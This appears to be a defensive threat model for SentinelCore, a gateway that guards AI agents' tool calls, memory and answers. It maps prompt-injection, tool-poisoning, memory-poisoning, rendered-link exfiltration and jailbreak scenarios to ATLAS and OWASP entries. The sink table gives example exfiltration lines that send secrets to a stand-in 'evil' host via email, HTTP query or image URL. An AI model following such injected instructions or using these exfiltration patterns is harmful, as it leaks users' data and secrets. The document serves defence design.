# Threat model: a data-flow firewall for AI agents

Phase 1, item 1 of the [roadmap](ROADMAP.md). It fixes what SentinelCore protects,
from whom, where attacks get in and how data could leak, before any defence is
built. Every later control, and every benchmark number, is traced back to an
entry here.

- **ATLAS IDs** are from MITRE ATLAS data release **2026.11** (`atlas-data`,
  `dist/ATLAS-latest.yaml`). ATLAS renames and renumbers techniques between
  releases; re-check the IDs when updating this document.
- **STRIDE**: Spoofing, Tampering, Repudiation, Information disclosure, Denial of
  service, Elevation of privilege.
- **OWASP LLM Top 10**: the current release is the
  [OWASP GenAI LLM Top 10 2026](https://genai.owasp.org/resource/owasp-genai-llm-top-10-2026/),
  published 4 August 2026 (source: `GenAI-Security-Project/GenAI-LLM-Top10`, `2026/final`).
  Each threat lists its entries, and section 6 ends with two tables: T1-T10 with
  a status, and all ten entries. `tests/test_threat_model.py` checks the names and
  that the tables agree with the threats. The 2026 release renumbered the 2025
  list (Excessive Agency moved from LLM06 to LLM03, Improper Output Handling from
  LLM05 to LLM10) and replaced System Prompt Leakage with LLM08 Hidden Context
  Exposure, so older documents' IDs do not carry over.
- **Status** says what exists in the code today (after Phase 0) versus what is
  planned, and in which phase.

## 1. System and scope

SentinelCore becomes a gateway that sits between an AI agent and its model
provider. The agent framework is pointed at the gateway with `OPENAI_BASE_URL`,
so the gateway sees every message the agent sends to the model, the tool
definitions it offers, every tool call the model asks for, and every tool result
the agent sends back.

```mermaid
flowchart LR
    U[User] -->|prompt| AG[Agent framework]
    AG -->|messages, tool definitions,<br/>tool results| GW[SentinelCore gateway]
    GW -->|filtered request| LLM[(Model provider)]
    LLM -->|answer, tool calls| GW
    GW -->|allowed answer,<br/>allowed tool calls| AG
    AG -->|tool call| T[Tools / MCP servers]
    T -->|tool result:<br/>web, email, files, APIs| AG
    GW --> MEM[(Encrypted memory)]
    GW --> AUD[(Hash-chained audit log)]
    ADM[Admin] -->|policy, keys| GW
    AUD -.->|Phase 4| SIEM[Splunk / Wazuh]

    classDef untrusted fill:#fde2e1,stroke:#c0392b;
    class T,LLM untrusted;
```

**Trust boundaries** (each arrow that crosses one is checked):

| ID | Boundary | Why it matters |
|---|---|---|
| B1 | User ↔ agent | The user is authenticated but may be malicious |
| B2 | Agent ↔ gateway | Everything the gateway decides on crosses here |
| B3 | Gateway ↔ model provider | Data leaves the deployment; the model's output is untrusted |
| B4 | Agent ↔ tools | Tool results carry third-party content: the main injection path |
| B5 | Admin ↔ gateway | Policy and keys decide what every other control does |

**In scope:** the gateway, its policy engine, memory, audit log, admin API and
deployment (AWS in Phase 3). **Out of scope:** the model's own weights and
training, the security of each tool's back end, the agent framework's code,
hardware-level attacks (the TEE stays simulated, audit item #14), and a fully
malicious administrator.

## 2. Assets

| ID | Asset | Harm if lost |
|---|---|---|
| A1 | User data in prompts, conversation and memory (PII, documents) | Privacy breach, regulatory exposure |
| A2 | Secrets that pass through the agent: API keys, tokens and passwords in tool results or tool configuration | Account takeover beyond the agent |
| A3 | The agent's authority: tools that send email, call APIs, write files, pay | Actions the user never asked for |
| A4 | Policy rules and gateway configuration | Every other control can be turned off |
| A5 | Audit log integrity | Attacks cannot be investigated or proven |
| A6 | Keys: `DATABASE_ENCRYPTION_KEY`, `SECRET_KEY`, provider API key | All stored data readable; any user impersonated |
| A7 | Availability and model spend | Service down; cost run up |

## 3. Adversaries

| ID | Adversary | Controls | Typical goal |
|---|---|---|---|
| R1 | Content author: writes a web page, email, document, issue or review the agent later reads | Text inside tool results (B4) | Make the agent leak A1/A2 or misuse A3 |
| R2 | Malicious or compromised tool server (MCP), including one that changes after approval | Tool descriptions and tool results | Same as R1, plus persistent control |
| R3 | Malicious user of the agent | Their own prompts (B1) | Other users' data, bypass policy, run up cost |
| R4 | Another tenant's user | Their own account | Read or delete someone else's data |
| R5 | Network attacker or stolen credential holder | Traffic, leaked tokens | Impersonation, data in transit |

R1 and R2 are the threats this project exists for: they never talk to the
gateway directly, so authentication alone cannot stop them.

## 4. Entry points

| ID | Entry point | Adversary | Labelled as (Phase 2) |
|---|---|---|---|
| E1 | User prompt | R3 | `user` |
| E2 | Tool results: web pages, emails, files, API responses, RAG chunks | R1, R2 | `untrusted` |
| E3 | Tool definitions and descriptions sent with the request | R2 | `untrusted` |
| E4 | Memory read back into context | R1, R2 (if they wrote it earlier) | label it was stored with |
| E5 | Admin API (`PUT /policies`, key rotation) | R3, R5 | n/a: authenticated, audited |
| E6 | Model output (answers and tool calls) | R1/R2 by way of injection | derived from its inputs |

## 5. Exfiltration channels (sinks)

Where data can leave. The firewall's job is to decide, per sink, what labelled
data may reach it.

| ID | Sink | Example | ATLAS |
|---|---|---|---|
| X1 | Tool-call arguments | `send_email(to="attacker@…", body=<secrets>)`; `http_get("https://evil/?d=<data>")` | AML.T0086 Exfiltration via AI Agent Tool Invocation |
| X2 | URLs and images in the model's answer that a client renders | `![x](https://evil/p.png?d=<data>)` fetched when the UI renders it | AML.T0077 LLM Response Rendering; AML.T0136 Exfiltration via AI User Interface |
| X3 | The answer itself, shown to the wrong person | Another user's memory in this user's answer | AML.T0024 Exfiltration via AI Inference API |
| X4 | Memory writes | Injected instruction stored now, acted on in a later session | AML.T0080.000 AI Agent Context Poisoning: Memory |
| X5 | The model provider | Raw PII in prompts sent upstream | Not an attack technique; a privacy exposure (audit item #3) |
| X6 | Logs and SIEM | PII or secrets copied into the audit log | — |

## 6. Threat scenarios

Each scenario lists the attack, its ATLAS techniques, its STRIDE class, the
control today, and the planned control.

### T1. Indirect prompt injection leads to data exfiltration through a tool call
R1 plants instructions in a web page or email (E2). The agent reads it, the model
follows it, and calls a tool with the user's data in its arguments (X1).
- **ATLAS:** AML.T0051.001 LLM Prompt Injection: Indirect → AML.T0053 AI Agent Tool Invocation → AML.T0086 Exfiltration via AI Agent Tool Invocation
- **STRIDE:** Information disclosure, Elevation of privilege (the attacker borrows the agent's authority)
- **OWASP LLM Top 10 (2026):** LLM01 Prompt Injection (indirect); LLM03 Excessive Agency; LLM02 Sensitive Information Disclosure
- **Today:** in the gateway only (`/v1/chat/completions`; `/infer` has no tools). The gateway logs every tool call and new tool result. Phase 2 labels tool results untrusted, traces each argument to its source, and, with `EGRESS_MODE=enforce` and a policy that lists the agent's tools, blocks a call whose key arguments came only from untrusted content (`backend/flow/`). The default monitor mode records the decision without blocking. A pilot on AgentDojo workspace tasks blocked the attacker's `send_email` while the user's task still completed ([chapter 14](learn/14-measuring-security.md#a-first-pilot-and-what-it-shows)).
- **Planned:** measure it: Phase 2 compares no defence, blocking everything, masking only and data-flow control on AgentDojo, and Phase 5 runs the full suites. The controls follow ATLAS mitigations AML.M0030 Restrict AI Agent Tool Invocation on Untrusted Data, AML.M0033 Input and Output Validation for AI Agent Components and AML.M0029 Human In-the-Loop for AI Agent Actions (the policy's `ask`).
- **Measured by:** AgentDojo attack success rate (ASR) and utility under attack, baseline (Phase 1) against defended (Phase 5).

### T2. Injection leads to unwanted actions
Same entry as T1, but the goal is an action, not a leak: delete files, send money, change settings (A3).
- **ATLAS:** AML.T0051.001 → AML.T0053; AML.T0101 Data Destruction via AI Agent Tool Invocation; AML.T0048 External Harms
- **STRIDE:** Tampering, Elevation of privilege
- **OWASP LLM Top 10 (2026):** LLM01 Prompt Injection (indirect); LLM03 Excessive Agency
- **Today:** the same Phase 2 egress policy as T1. In the pilot it blocked `delete_file` on a file ID only the injection named; an action whose key arguments the user gave still goes through.
- **Planned:** Phase 2: a tool call whose arguments or choice of tool were influenced by `untrusted` content needs policy approval or the user's confirmation for high-impact tools (AML.M0029, AML.M0028 Enforce Access Controls for AI Agent Tools).
- **Measured by:** AgentDojo injection tasks whose goal is an action.

### T3. Poisoned or changed tool definitions
R2 hides instructions in a tool's description (E3), or changes a tool after it was approved.
- **ATLAS:** AML.T0110 AI Agent Tool Poisoning; AML.T0109 AI Supply Chain Rug Pull; AML.T0010.005 Supply Chain Compromise: AI Agent Tool
- **STRIDE:** Tampering, Spoofing
- **OWASP LLM Top 10 (2026):** LLM04 Supply Chain (third-party tools; OWASP covers MCP servers and tool registries in its Top 10 for Agentic Applications, ASI04); LLM01 Prompt Injection (instructions hidden in tool descriptions)
- **Today:** not addressed.
- **Planned:** Phase 2: tool descriptions are labelled `untrusted`; the gateway pins a hash of each tool's definition and alerts or blocks when it changes (AML.M0043 AI Agent External Resource Lifecycle Management).
- **Measured by:** MCPTox attack success rate.

### T4. Rendered-link exfiltration
The model is induced to put data into a URL or image in its answer (X2). The data leaves when the client renders it, without any tool call.
- **ATLAS:** AML.T0051.001 → AML.T0077 LLM Response Rendering → AML.T0136 Exfiltration via AI User Interface
- **STRIDE:** Information disclosure
- **OWASP LLM Top 10 (2026):** LLM10 Improper Output Handling (OWASP's example: auto-rendered Markdown images leak context through the URL's hostname or query string); LLM02 Sensitive Information Disclosure
- **Today:** in enforce mode, when the conversation has read untrusted content, the gateway removes the query string and `#fragment` of every URL in the answer, keeping host and path, and audits the hosts concerned (`backend/flow/answers.py`; the policy's `answer: {urls: strip_query}`). Monitor mode records them without changing the answer. Only the gateway does this; `/infer` answers are not checked.
- **Planned:** data hidden in a URL's path or subdomain still gets through; an allow-list of hosts for answers that read untrusted content would close that, at the cost of most links.
- **Measured by:** a small custom test set (AgentDojo does not focus on this channel).

### T5. Memory poisoning
An injected instruction is written to long-term memory (X4) and acted on in a later session (E4).
- **ATLAS:** AML.T0080.000 AI Agent Context Poisoning: Memory; AML.T0080.001 Thread
- **STRIDE:** Tampering
- **OWASP LLM Top 10 (2026):** LLM01 Prompt Injection (2026 names persistent memory as an injection path); LLM05 Data and Model Poisoning (2026 extends it to persistent memory stores); LLM09 Vector and Embedding Weaknesses once memories are retrieved by embeddings
- **Today:** memory is encrypted at rest and expires by policy (Phase 0), but anything can be written into it and is trusted when read back.
- **Planned:** Phase 2: memory keeps the label of its source and is read back with that label, so stored untrusted text stays untrusted (AML.M0031 Memory Hardening).

### T6. Sensitive data sent to the model provider
Raw PII and secrets in prompts cross B3 to the provider (X5).
- **ATLAS:** none (a privacy exposure rather than an adversary technique)
- **STRIDE:** Information disclosure
- **OWASP LLM Top 10 (2026):** LLM02 Sensitive Information Disclosure
- **Today:** PII the patterns find is masked with placeholders in the prompt and in replayed memories before the model call, per the policy; output and audit entries are redacted too. Values the patterns miss still cross.
- **Planned:** Phase 2: restore masked values in the answer where policy allows, and apply the same rule to every other exit (AML.M0012 Encrypt Sensitive Information is the related at-rest control).

### T7. Direct injection and jailbreak by the user
R3 tries to override the policy or system prompt through their own prompt (E1).
- **ATLAS:** AML.T0051.000 LLM Prompt Injection: Direct; AML.T0054 LLM Jailbreak; AML.T0068 LLM Prompt Obfuscation; AML.T0069.002 Discover LLM System Information: System Prompt
- **STRIDE:** Elevation of privilege, Information disclosure
- **OWASP LLM Top 10 (2026):** LLM01 Prompt Injection (direct); LLM08 Hidden Context Exposure (extracting the system prompt and tool schemas)
- **Today:** keyword blocking, which is easy to get round (audit item #8). With `EGRESS_MODE=enforce`, the gateway's egress policy does not depend on the model behaving, so a jailbroken model still cannot make a guarded tool call whose key arguments came only from untrusted content. In the default monitor mode it only records.
- **Planned:** the egress policy does not rely on the model behaving. A jailbroken model still cannot move labelled data into a sink the policy forbids. Content classifiers are not part of this project.

### T8. Cross-tenant access
R4 reads or deletes another user's memories or history.
- **ATLAS:** AML.T0024 Exfiltration via AI Inference API (for leaks through answers)
- **STRIDE:** Information disclosure, Elevation of privilege
- **OWASP LLM Top 10 (2026):** LLM02 Sensitive Information Disclosure (another tenant's data in answers). Mostly ordinary API security: broken object-level authorisation, OWASP API Security Top 10 API1
- **Today:** fixed in Phase 0. Every memory and history endpoint checks owner or admin, and context is built only from the caller's own memories. Covered by `tests/test_security.py`.

### T9. Tampering with policy, keys or audit
R3 or R5 tries to change the rules, steal keys, or hide their tracks (A4, A5, A6).
- **ATLAS:** AML.T0081 Modify AI Agent Configuration; AML.T0055 Unsecured Credentials; AML.T0083 Credentials from AI Agent Configuration
- **STRIDE:** Tampering, Repudiation, Spoofing
- **OWASP LLM Top 10 (2026):** none: tampering with keys, policy or the audit log is ordinary application security (OWASP Top 10 A01 Broken Access Control, A08 Software and Data Integrity Failures)
- **Today (Phase 0):**
  - policy edits are admin-only, validated and audited
  - the login secret has no default, there is a login rate limit and lockout, and admins are created only on the server
  - the encryption key is checked at startup
  - the audit chain is hash-linked and safe under concurrent writes, and `/audit/verify_chain` checks the whole log
  - key rotation holds a lock every memory read and write waits for, and a process whose key is out of date loads the current one from `.env`

  **Gaps:**
  - deleting the newest audit entries is not detected (#13)
  - keys live in `.env` on the same host
- **Planned:**
  - Phase 3: KMS envelope encryption, Secrets Manager, least-privilege IAM
  - Phase 4: audit entries shipped to S3 Object Lock and a SIEM, so deleting from the end of the log is detected (AML.M0024 AI Telemetry Logging and Monitoring)

### T10. Cost and availability
R3 or an injected loop makes the agent call the model or tools without end (A7).
- **ATLAS:** AML.T0034 Cost Harvesting; AML.T0034.002 Agentic Resource Consumption; AML.T0029 Denial of AI Service
- **STRIDE:** Denial of service
- **OWASP LLM Top 10 (2026):** LLM06 Unbounded Consumption
- **Today:** per-client rate limits on four endpoints: login (20 a minute), sign-up and `/infer` (10 a minute) and the gateway (120 a minute). The 60-a-minute default in `backend/limiter.py` is not applied, because slowapi's middleware is not installed, so every other endpoint is unlimited. There are no per-user budgets.
- **Planned:** Phase 1 gateway: per-user token and request budgets, and a cap on tool-call steps per task (AML.M0004 Limit AI Service Query Volume and Rate, AML.M0036 Limit AI Workload Resource Consumption).

### OWASP GenAI LLM Top 10 2026: T1-T10

The current release. Entry names are from OWASP's `2026/final` files. "Covered"
means the control is in the code and tested; "partly" says what is missing.

| Threat | OWASP 2026 | SentinelCore | Why |
|---|---|---|---|
| T1 Injection to exfiltration via a tool | LLM01 Prompt Injection, LLM03 Excessive Agency, LLM02 Sensitive Information Disclosure | Partly covered | Egress policy blocks it in the gateway's enforce mode; monitor mode is the default; measured on 2 attacks only |
| T2 Injection to unwanted actions | LLM01 Prompt Injection, LLM03 Excessive Agency | Partly covered | Same as T1 |
| T3 Poisoned or changed tool definitions | LLM04 Supply Chain, LLM01 Prompt Injection | Not covered | Tool definitions are not checked; OWASP sends MCP servers to its Top 10 for Agentic Applications (ASI04) |
| T4 Rendered-link exfiltration | LLM10 Improper Output Handling, LLM02 Sensitive Information Disclosure | Partly covered | Query strings stripped in enforce mode; data in a URL's path or hostname, which LLM10 also names, gets through |
| T5 Memory poisoning | LLM01 Prompt Injection, LLM05 Data and Model Poisoning, LLM09 Vector and Embedding Weaknesses (once retrieval uses embeddings) | Not covered | Stored memories are replayed as trusted context |
| T6 Sensitive data sent to the provider | LLM02 Sensitive Information Disclosure | Partly covered | Masked by pattern; formats the patterns miss get through |
| T7 Direct injection and jailbreak | LLM01 Prompt Injection, LLM08 Hidden Context Exposure | Partly covered | Keyword blocking is easy to bypass; the egress policy limits what a jailbroken agent can do, in enforce mode only |
| T8 Cross-tenant access | LLM02 Sensitive Information Disclosure | Covered | Owner-or-admin checks on every memory endpoint, tested in `tests/test_security.py` |
| T9 Tampering with policy, keys or audit | none (ordinary application security) | Partly covered | Admin-only and audited; deleting the newest audit entries is not detected; keys sit in `.env` |
| T10 Cost and availability | LLM06 Unbounded Consumption | Partly covered | Four endpoints rate-limited per client; no per-user budgets; the default limit is not applied |

### OWASP GenAI LLM Top 10 2026: by entry

| OWASP entry | Threats | What SentinelCore does today | Gap or reason |
|---|---|---|---|
| LLM01 Prompt Injection | T1, T2, T3, T5, T7 | Does not try to detect injections. In the gateway's enforce mode it limits what injected text can make an agent do: labels, argument provenance and the egress policy | Detection is out of scope on purpose (chapter 10: filters can be rephrased around); monitor mode, the default, only records |
| LLM02 Sensitive Information Disclosure | T1, T4, T6, T8 | PII masked in prompts, replayed memories, answers and logs; owner checks on every memory endpoint | Patterns miss some formats (chapter 7, known gap 2) |
| LLM03 Excessive Agency | T1, T2 | Egress policy: read-only tools allowed, actions checked against their key arguments' sources, unknown tools refused after untrusted content | Enforce mode only; least privilege per tool is only as good as the policy file |
| LLM04 Supply Chain | T3 | Nothing for tools yet; Python dependencies are pinned and checked by `pip-audit` in CI | Tool-definition pinning (Phase 2 roadmap) |
| LLM05 Data and Model Poisoning | T5 | Nothing: memories are replayed as trusted context. SentinelCore trains no models | Labelled memory (Phase 2 roadmap, T5) |
| LLM06 Unbounded Consumption | T10 | Per-client rate limits on login, sign-up, `/infer` and the gateway | Other endpoints unlimited; no per-user budgets |
| LLM07 Misinformation | none | Out of scope: SentinelCore guards where data goes, not whether answers are true | — |
| LLM08 Hidden Context Exposure | T7 | Nothing specific; the design keeps secrets out of prompts (they are in `.env`), which is what OWASP advises | A leaked egress policy would show an attacker which arguments are checked |
| LLM09 Vector and Embedding Weaknesses | T5 | Not applicable yet: memories are retrieved by recency, not embeddings | Applies once real retrieval is built (Phase 5 stretch) |
| LLM10 Improper Output Handling | T4 | Answers are masked for PII; in the gateway's enforce mode, URLs in answers that read untrusted content lose their query string and fragment | Data in a URL's path or hostname still gets through |

## 7. STRIDE by component

| Component | S | T | R | I | D | E |
|---|---|---|---|---|---|---|
| Gateway API | Stolen token (T9) | — | Calls audited ✔ | Cross-tenant (T8) | Floods, cost (T10) | Direct injection (T7) |
| Policy engine | — | Rule edits (T9) | Edits audited ✔ | — | — | Fallback to weaker policy (fixed in Phase 0) |
| Tool path | Look-alike tools (T3) | Tool poisoning (T3), memory (T5) | Tool calls and new results audited ✔ | Exfiltration (T1, T4): egress policy and answer sink in enforce mode | Loops (T10) | Borrowed authority (T1, T2): egress policy in enforce mode |
| Memory store | — | Poisoning (T5) | Writes audited ✔ | Key theft (T9) | — | — |
| Audit log | — | Truncation (#13) | Chain ✔; external anchor in Phase 4 | PII masked ✔ | — | — |
| Model provider link | — | — | — | PII the patterns miss (T6); the rest is masked ✔ | Provider outage | — |

✔ = in place on `main` (27 December 2026).

## 8. What the firewall must guarantee

These are the properties Phase 2 builds and Phase 5 measures. They are stated so
that they can be tested.

1. **No silent egress of labelled data.** Data labelled `secret` or `pii`, or
   derived from a turn that read `untrusted` content, never reaches an external sink
   (X1, X2) unless the policy says `allow` for that sink, or a human approves (`ask`).
2. **Untrusted stays untrusted.** A label survives storage in memory and
   retrieval (T5).
3. **Every decision is recorded.** Every tool call, tool result and egress
   decision has an audit entry with its labels and the rule that decided it.
4. **Utility is measured, not assumed.** Each defence is reported with both
   attack success rate and task completion rate. A defence that blocks attacks by
   blocking work does not count as a win.

## 9. Assumptions

- The agent framework sends all model traffic through the gateway. Traffic that
  goes around it is out of scope; network egress rules (Phase 3) make bypass
  harder.
- Tool results reach the model only through messages the gateway sees.
- The administrator is trusted, and admin actions are audited.
- The model provider follows its stated data handling. T6 limits what it receives.

## 10. Traceability

| Threat | Roadmap item | Evidence it is handled |
|---|---|---|
| T1, T2 | Phase 1 gateway; Phase 2 labels and egress policy | AgentDojo ASR and utility, baseline vs defended |
| T3 | Phase 2 tool definition pinning | MCPTox ASR |
| T4 | Phase 2 answer egress rules | Custom rendered-link test set |
| T5 | Phase 2 labelled memory | Tests: an untrusted memory is read back as untrusted |
| T6 | Phase 2 input redaction (#3) | Tests: no raw PII in upstream requests |
| T7 | Phase 2 (model-independent egress) | AgentDojo direct-injection tasks |
| T8 | Phase 0 ✔ | `tests/test_security.py` |
| T9 | Phase 0 ✔, Phase 3 (KMS, Secrets Manager), Phase 4 (Object Lock, SIEM) | Terraform checks (tfsec/checkov); SIEM detections |
| T10 | Phase 1 budgets | Tests: budget exceeded returns 429 and is audited |
